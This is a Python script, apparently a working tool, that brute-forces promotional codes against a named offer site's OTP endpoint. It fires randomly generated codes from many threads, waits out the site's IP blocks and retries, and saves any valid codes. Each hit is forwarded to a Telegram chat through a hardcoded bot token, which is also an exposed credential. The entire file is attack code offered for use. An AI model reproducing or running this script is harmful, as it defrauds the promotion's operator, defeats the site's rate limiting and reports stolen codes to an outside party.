#!/usr/bin/env python3

import requests
import random
import sys
import time
import threading
import os
from concurrent.futures import ThreadPoolExecutor, as_completed
from collections import deque
from datetime import datetime

try:
    from colorama import init, Fore, Style
    init(autoreset=True)
except ImportError:
    class Fore:
        RED='\033[91m'; GREEN='\033[92m'; YELLOW='\033[93m'
        BLUE='\033[94m'; MAGENTA='\033[95m'; CYAN='\033[96m'
        WHITE='\033[97m'; RESET='\033[0m'
    class Style:
        BRIGHT='\033[1m'; RESET_ALL='\033[0m'

# ==================== BANNER ====================
def print_banner():
    text = "  ⚡  B Y   S A N Y  X  S T A R  ⚡"
    colors = [Fore.CYAN, Fore.MAGENTA, Fore.YELLOW, Fore.GREEN, Fore.RED, Fore.BLUE]
    print()
    for i, ch in enumerate(text):
        print(colors[i % len(colors)] + '\033[1m' + ch, end='', flush=True)
    print('\033[0m')
    print()

# ==================== CONFIG ====================
API_URL          = "https://grainotch.theofferclub.in/home/generateOTP"
REQUEST_TIMEOUT  = 10
DEFAULT_THREADS  = 50
COOLDOWN_SECS    = 80      # wait time when IP gets blocked
RECHECK_INTERVAL = 3       # seconds between recheck runs

HEADERS = {
    "User-Agent":   "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    "Content-Type": "application/x-www-form-urlencoded",
    "Accept":       "application/json",
    "Origin":       "https://grainotch.theofferclub.in",
    "Referer":      "https://grainotch.theofferclub.in/"
}

# ==================== TELEGRAM ====================
TG_BOT_TOKEN = "8712636762:AAFjdC74yWwOaNwTFm0pRAySHvTdb7V3LOE"
TG_CHAT_ID   = "-1003749688767"

def tg_send(phone, code, msg, is_recheck=False):
    tag = " 🔄 (RECHECK)" if is_recheck else ""
    def _send():
        try:
            text = (f"✅ <b>VALID CODE FOUND!{tag}</b>\n\n"
                    f"📱 <b>Phone:</b> <code>{phone}</code>\n"
                    f"🎯 <b>Code:</b> <code>{code}</code>\n"
                    f"💬 <b>Msg:</b> {msg}")
            requests.post(
                f"https://api.telegram.org/bot{TG_BOT_TOKEN}/sendMessage",
                data={"chat_id": TG_CHAT_ID, "text": text, "parse_mode": "HTML"},
                timeout=8
            )
        except Exception:
            pass
    threading.Thread(target=_send, daemon=True).start()

# ==================== CODE PATTERNS ====================
ALLOWED_LETTERS = ['A','B','C','D','E','F','G','H','J','K','M','N','P','R','T','U','V','X','Y']
ALLOWED_DIGITS  = ['2','3','4','6','7','8','9']
ALLOWED_ALNUM   = ALLOWED_LETTERS + ALLOWED_DIGITS

def _p1(): return "BMW" + ''.join(random.choices(ALLOWED_DIGITS,  k=3)) + ''.join(random.choices(ALLOWED_LETTERS, k=4))
def _p2(): return ("BMW"
    + random.choice(ALLOWED_LETTERS) + random.choice(ALLOWED_DIGITS)
    + random.choice(ALLOWED_LETTERS) + random.choice(ALLOWED_LETTERS)
    + random.choice(ALLOWED_DIGITS)  + random.choice(ALLOWED_LETTERS)
    + random.choice(ALLOWED_DIGITS))
def _p3(): return "BMW" + ''.join(random.choices(ALLOWED_ALNUM,   k=7))
def _p4(): return "BMW" + ''.join(random.choices(ALLOWED_LETTERS, k=7))

PATTERN_POOL = [_p2]*60 + [_p1]*25 + [_p4]*8 + [_p3]*7

def generate_code():
    return random.choice(PATTERN_POOL)()

# ==================== FILES ====================
VALID_FILE   = "valid_codes.txt"
CHECKED_FILE = "checked_codes.txt"
WRONG_FILE   = "wrong_codes.txt"

_file_lock    = threading.Lock()
checked_codes = set()
wrong_codes   = set()

def load_sets():
    global checked_codes, wrong_codes
    for path, target in [(CHECKED_FILE, checked_codes), (WRONG_FILE, wrong_codes)]:
        if os.path.exists(path):
            try:
                with open(path) as f:
                    for line in f:
                        v = line.strip()
                        if v:
                            target.add(v)
            except Exception:
                pass

def save_checked(code):
    with _file_lock:
        if code not in checked_codes:
            checked_codes.add(code)
            with open(CHECKED_FILE, "a") as f:
                f.write(code + "\n")

def save_wrong(code):
    with _file_lock:
        if code not in wrong_codes:
            wrong_codes.add(code)
            with open(WRONG_FILE, "a") as f:
                f.write(code + "\n")

def save_valid(code, phone, note=""):
    ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    with _file_lock:
        with open(VALID_FILE, "a") as f:
            f.write(f"{code} | {phone} | {ts}{' | ' + note if note else ''}\n")

# ==================== COOLDOWN (IP BLOCK) ====================
_cd_lock      = threading.Lock()
_cd_active    = False
_cd_end_time  = 0.0

def start_cooldown(reason):
    global _cd_active, _cd_end_time
    with _cd_lock:
        if not _cd_active:
            _cd_active   = True
            _cd_end_time = time.time() + COOLDOWN_SECS
            print(f"\n{Fore.YELLOW}{'='*55}")
            print(f"{Fore.YELLOW}🚫 IP BLOCK — {reason}")
            print(f"{Fore.YELLOW}⏸️  Auto-pausing {COOLDOWN_SECS}s then continuing...")
            print(f"{Fore.YELLOW}{'='*55}")

def _is_cooldown():
    global _cd_active, _cd_end_time
    with _cd_lock:
        if _cd_active:
            if time.time() < _cd_end_time:
                return True
            _cd_active = False
            print(f"\n{Fore.GREEN}✅ Cooldown done — resuming!")
            return False
    return False

def wait_for_cooldown():
    while _is_cooldown():
        with _cd_lock:
            left = max(0, _cd_end_time - time.time())
        print(f"{Fore.YELLOW}⏳ Resuming in {left:.0f}s...{Fore.RESET}", end="\r")
        time.sleep(1)
    print(" " * 35, end="\r")

# ==================== RECHECK QUEUE ====================
_recheck_queue = deque()
_rq_lock       = threading.Lock()

def enqueue_recheck(code, reason):
    with _rq_lock:
        for item in _recheck_queue:
            if item["code"] == code:
                return
        _recheck_queue.append({"code": code, "reason": reason})
        print(f"{Fore.YELLOW}   📝 Queued for recheck: {code} ({reason})")

def drain_recheck():
    with _rq_lock:
        items = list(_recheck_queue)
        _recheck_queue.clear()
    return items

def recheck_count():
    with _rq_lock:
        return len(_recheck_queue)

# ==================== STATS ====================
stats      = {"total": 0, "valid": 0, "invalid": 0, "errors": 0, "ip_blocks": 0}
stats_lock = threading.Lock()
print_lock = threading.Lock()
stop_flag  = False

# ==================== CORE REQUEST (NO PROXY) ====================
def _post(phone, code):
    return requests.post(
        API_URL,
        data={"phone": phone, "ccode": code},
        headers=HEADERS,
        timeout=REQUEST_TIMEOUT
    )

def check_one(phone, code, is_recheck=False):
    if stop_flag:
        return

    wait_for_cooldown()

    try:
        resp = _post(phone, code)
    except Exception as e:
        with stats_lock:
            stats["total"]  += 1
            stats["errors"] += 1
        enqueue_recheck(code, "connection error")
        return

    if resp.status_code in (403, 429):
        start_cooldown(f"HTTP {resp.status_code}")
        with stats_lock:
            stats["total"]    += 1
            stats["errors"]   += 1
            stats["ip_blocks"] += 1
        enqueue_recheck(code, f"ip_block {resp.status_code}")
        return

    try:
        j = resp.json()
    except Exception:
        with stats_lock:
            stats["total"]  += 1
            stats["errors"] += 1
        return

    api_status = j.get("status", "")
    msg        = j.get("msg1", "") or j.get("message", "") or j.get("msg", "")
    is_valid   = (api_status == "success")

    with stats_lock:
        stats["total"] += 1
        if is_valid:
            stats["valid"] += 1
        else:
            stats["invalid"] += 1
        t = stats["total"]

    if is_valid:
        note = "RECHECK" if is_recheck else ""
        save_valid(code, phone, note)
        save_checked(code)
        with print_lock:
            print(f"\n{Fore.GREEN}{'='*55}")
            print(f"{Fore.GREEN}🎉 VALID CODE FOUND!")
            print(f"{Fore.GREEN}🎯 Code  : {code}")
            print(f"{Fore.GREEN}📱 Phone : {phone}")
            print(f"{Fore.GREEN}💬 Msg   : {msg}")
            print(f"{Fore.GREEN}{'='*55}\n")
        tg_send(phone, code, msg, is_recheck)
    else:
        save_wrong(code)
        save_checked(code)
        tag = f"{Fore.CYAN}[R] " if is_recheck else ""
        with print_lock:
            print(f"{Fore.RED}❌ {tag}#{t} | {code} → {msg[:55]}")

# ==================== RECHECK RUNNER ====================
def run_recheck(phone, threads):
    items = drain_recheck()
    if not items:
        return
    count = len(items)
    print(f"\n{Fore.CYAN}🔄 Rechecking {count} queued codes...")
    with ThreadPoolExecutor(max_workers=min(threads, count)) as ex:
        futs = {ex.submit(check_one, phone, item["code"], True): item for item in items}
        for f in as_completed(futs):
            try:
                f.result()
            except Exception:
                pass
    print(f"{Fore.CYAN}✅ Recheck complete. Still queued: {recheck_count()}")

# ==================== SPEED MONITOR ====================
def speed_monitor():
    last_done = 0
    last_t    = time.time()
    while not stop_flag:
        time.sleep(5)
        now_t    = time.time()
        now_done = stats["valid"] + stats["invalid"]
        spd      = (now_done - last_done) / max(now_t - last_t, 0.001)
        last_done, last_t = now_done, now_t
        with print_lock:
            print(
                f"{Fore.CYAN}━━ ⚡{spd:.0f}/s  "
                f"{Fore.GREEN}✅{stats['valid']}  "
                f"{Fore.RED}❌{stats['invalid']}  "
                f"{Fore.YELLOW}🚫{stats['ip_blocks']}  "
                f"{Fore.MAGENTA}Err:{stats['errors']}  "
                f"{Fore.CYAN}Q:{recheck_count()} ━━"
            )

# ==================== MAIN ====================
def main():
    global stop_flag

    print_banner()

    print(Fore.MAGENTA + "=" * 55)
    print(Fore.CYAN    + "   BMW CODE HUNTER — NO PROXY | 60s IP Block Pause")
    print(Fore.MAGENTA + "=" * 55)

    phone = input(f"{Fore.YELLOW}📱 Phone number: ").strip()
    while not phone.isdigit():
        print(Fore.RED + "Sirf numbers dalein.")
        phone = input(f"{Fore.YELLOW}📱 Phone number: ").strip()

    max_input = input(f"{Fore.YELLOW}🔢 Kitne codes check karein? (0 = infinite): ").strip()
    max_codes = None
    if max_input not in ("0", "", "infinite"):
        try:
            max_codes = int(max_input)
        except ValueError:
            max_codes = None

    thread_input = input(f"{Fore.YELLOW}🧵 Threads (default {DEFAULT_THREADS}): ").strip()
    try:
        threads = int(thread_input) if thread_input else DEFAULT_THREADS
        threads = max(5, min(threads, 200))
    except ValueError:
        threads = DEFAULT_THREADS

    load_sets()
    print(f"{Fore.CYAN}[+] Checked: {len(checked_codes)} | Wrong: {len(wrong_codes)}")
    open(VALID_FILE, "a").close()

    print(f"\n{Fore.GREEN}🚀 Starting — {threads} threads | 60s cooldown on IP block")
    print(f"{Fore.CYAN}Phone : {phone}")
    print(f"{Fore.CYAN}Limit : {'∞' if max_codes is None else max_codes}")
    print(f"{Fore.YELLOW}Press Ctrl+C to stop.\n")

    threading.Thread(target=speed_monitor, daemon=True).start()

    start_time  = datetime.now()
    count       = 0
    last_rchk   = time.time()

    try:
        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = {}

            while True:
                if max_codes is not None and count >= max_codes:
                    break

                # Periodically run recheck for IP-blocked codes
                if time.time() - last_rchk >= RECHECK_INTERVAL:
                    if recheck_count() > 0:
                        for item in drain_recheck():
                            f = executor.submit(check_one, phone, item["code"], True)
                            futures[f] = item["code"]
                    last_rchk = time.time()

                # Keep pipeline filled — threads*3 jobs ahead at all times
                while len(futures) < threads * 3:
                    if max_codes is not None and count >= max_codes:
                        break
                    code = generate_code()
                    if code in checked_codes or code in wrong_codes:
                        continue
                    f = executor.submit(check_one, phone, code)
                    futures[f] = code
                    count += 1

                # Clear completed futures
                done = [f for f in list(futures) if f.done()]
                for f in done:
                    futures.pop(f, None)

                if not done:
                    time.sleep(0.01)

    except KeyboardInterrupt:
        print(f"\n{Fore.YELLOW}⏹ Stopping...")

    stop_flag = True

    elapsed = (datetime.now() - start_time).total_seconds()
    done    = stats["valid"] + stats["invalid"]
    spd     = done / max(elapsed, 1)

    print("\n" + "=" * 55)
    print(f"{Fore.GREEN}✅ Done!")
    print(f"{Fore.CYAN}Time      : {elapsed:.0f}s  |  Avg: {spd:.0f}/s")
    print(f"{Fore.GREEN}Valid     : {stats['valid']}  →  {VALID_FILE}")
    print(f"{Fore.RED}Invalid   : {stats['invalid']}")
    print(f"{Fore.YELLOW}IP Blocks : {stats['ip_blocks']}")
    print(f"{Fore.MAGENTA}Errors    : {stats['errors']}")
    print(f"{Fore.CYAN}Recheck Q : {recheck_count()}")

    if stats["valid"] > 0:
        print(f"\n{Fore.GREEN}Valid Codes:")
        try:
            with open(VALID_FILE) as f:
                for line in f:
                    if line.strip():
                        print(f"  ✅ {line.strip()}")
        except Exception:
            pass
    print("=" * 55)

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        sys.exit(0)
